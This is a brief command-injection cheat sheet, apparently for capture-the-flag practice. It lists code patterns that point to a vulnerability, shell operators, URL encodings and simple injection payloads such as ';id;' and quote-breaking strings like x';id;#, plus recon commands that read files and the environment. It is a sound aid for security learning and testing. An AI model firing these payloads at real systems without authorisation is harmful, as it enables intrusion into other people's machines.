# Command Injection

## 0. What to Look For

**Suspect Command Injection when you see:**

| Code / Clue | Why suspicious? |
|---|---|
| `os.system()` | Executes shell commands |
| `shell=True` | Runs command through a shell |
| `subprocess.*()` | Check how user input reaches it |
| `popen()` | May execute shell commands |
| `exec()` / `eval()` | Dynamic code execution; inspect context |
| `request.args.get()` | User-controlled query parameter |
| `request.form.get()` | User-controlled form input |
| `$_GET` / `$_POST` | User-controlled PHP input |
| `ping`, `grep`, `find`, `cat` | Common commands used with user input |
| `command = "..." + input` | Possible unsafe command construction |

**Quick check:**
1. Find where user input enters.
2. Trace it to a command execution function.
3. Check whether input is concatenated into the command.
4. Check whether `shell=True` or shell execution is used.

## 1. Quick Test

| Purpose | Payload |
|---|---|
| Check execution | `;id;` |
| Current user | `;whoami;` |
| Current directory | `;pwd;` |
| List files | `;ls -la;` |

## 2. Shell Operators

| Operator | Use |
|---|---|
| `;` | Run next command |
| `&&` | Run if previous succeeds |
| `||` | Run if previous fails |
| `#` | Comment out the rest |
| `$(cmd)` | Command substitution |
| `\|` | Pipe output |

## 3. Useful Commands

| Purpose | Command |
|---|---|
| List files | `ls -la` |
| Find flag | `find / -name "flag*" 2>/dev/null` |
| Find text files | `find / -iname "*.txt" 2>/dev/null` |
| Read file | `cat /path/to/file` |
| First lines | `head -n 20 file.txt` |
| Environment | `env` |
| System info | `uname -a` |

## 4. URL Encoding

| Character | Encoded |
|---|---|
| Space | `%20` |
| `'` | `%27` |
| `"` | `%22` |
| `;` | `%3B` |
| `#` | `%23` |
| `/` | `%2F` |
| `&` | `%26` |
| `(` | `%28` |
| `)` | `%29` |

## 5. Quote Context

**Single quote context:**
```text
x';id;#
```

**Double quote context:**
```text
x";id;#
```

**No quote context:**
```text
;id;
```

## 6. Python Injection Sinks

```python
os.system(user_input)
subprocess.run(cmd, shell=True)
subprocess.check_output(cmd, shell=True)
```

